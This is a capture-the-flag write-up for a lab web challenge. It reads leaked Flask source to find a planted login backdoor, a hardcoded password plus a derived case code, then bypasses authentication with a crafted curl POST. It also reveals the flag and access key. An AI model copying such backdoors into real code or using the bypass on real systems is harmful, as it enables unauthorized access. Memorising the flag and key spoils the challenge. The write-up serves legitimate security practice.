# Challenge 03 — Saul's Portal

**Target:** `10.20.3.242:8085`
**Flag:** `flag{saul_legacy_case_code_bypass}`
**Access Key:** `06373ce7a056fd4ed1ab48bf9624405e2b5dad4aa1c85bc9f2eea76c3bdf6977`

The fix here came from reading the source, not guessing at the login
form. Every command below ran for real against the live app.

---

## Step 1 — Get the source

```bash
curl -s http://10.20.3.242:8085/download -o source.zip
unzip source.zip -d extracted
```

Downloads and unpacks the app's own Flask source, so the login logic can
be read directly instead of probed blind from outside.

---

## Step 2 — Find the backdoor

```bash
grep -n "legacy_case_override" -A 15 app.py
```

Output:

```
19:def legacy_case_override(username, password, case_code):
20-    # TODO: remove after the KEN WINSLOW settlement paperwork is imported.
21-    normalized = normalize(username)
22-    if not normalized.startswith("saul"):
23-        return False
24-    if "admin" not in normalized:
25-        return False
26-    if password != "billable":
27-        return False
28-    return hmac.compare_digest(case_code, expected_case_code(username))
29-
30-
31-def valid_login(username, password, case_code):
32-    # Main path looks strict, but production password is not in this bundle.
33-    if normalize(username) == "admin" and password == ADMIN_PASSWORD:
34-        return True
--
37:    return legacy_case_override(username, password, case_code)
38-
39-
40-@app.post("/login")
41-def login():
42-    username = request.form.get("username", "")
43-    password = request.form.get("password", "")
44-    case_code = request.form.get("case_code", "")
45-    if valid_login(username, password, case_code):
46-        return render_template("restricted.html", flag=FLAG)
47-    return "denied", 403
```

A leftover "legacy" code path gets checked whenever the main admin login
fails, and it only needs three things: a username that normalizes to
something starting with "saul" and containing "admin," the hardcoded
password `billable`, and a `case_code` matching
`expected_case_code(username)`.

---

## Step 3 — Work out the exact case_code

```bash
grep -n "^def normalize" -A 5 app.py
grep -n "expected_case_code" -A 2 app.py
```

Output:

```
def normalize(value):
    return "".join(ch for ch in value.lower() if ch.isalnum())

def expected_case_code(username):
    normalized = normalize(username)
    return f"{len(normalized)}-{normalized[:4]}-{normalized[-5:]}"
```

`normalize()` lowercases the username and **strips every non-letter,
non-digit character** — so `saul_admin` becomes `sauladmin` (the
underscore is removed), which is 9 characters long. The formula is then
`{length}-{first 4 chars}-{last 5 chars}` → `9-saul-admin`.

---

## Step 4 — Confirm the real endpoint

The first attempt against `/` returned:

```
405 Method Not Allowed
```

The route decorator in the source (`@app.post("/login")`) shows the real
path is `/login`, not `/`.

---

## Step 5 — Log in for real

```bash
curl -s -X POST http://10.20.3.242:8085/login \
  -d "username=saul_admin&password=billable&case_code=9-saul-admin"
```

Output:

```html
<h1><span>OK</span> Case Won</h1>
<p class="lede">Welcome, saul_admin. Saul already filed the paperwork.</p>
...
<p class="flag">flag{saul_legacy_case_code_bypass}</p>
...
<p class="flag">ACCESS_KEY=06373ce7a056fd4ed1ab48bf9624405e2b5dad4aa1c85bc9f2eea76c3bdf6977</p>
```

Every value in the request (`username`, `password`, `case_code`) was
derived directly from the source, not guessed.
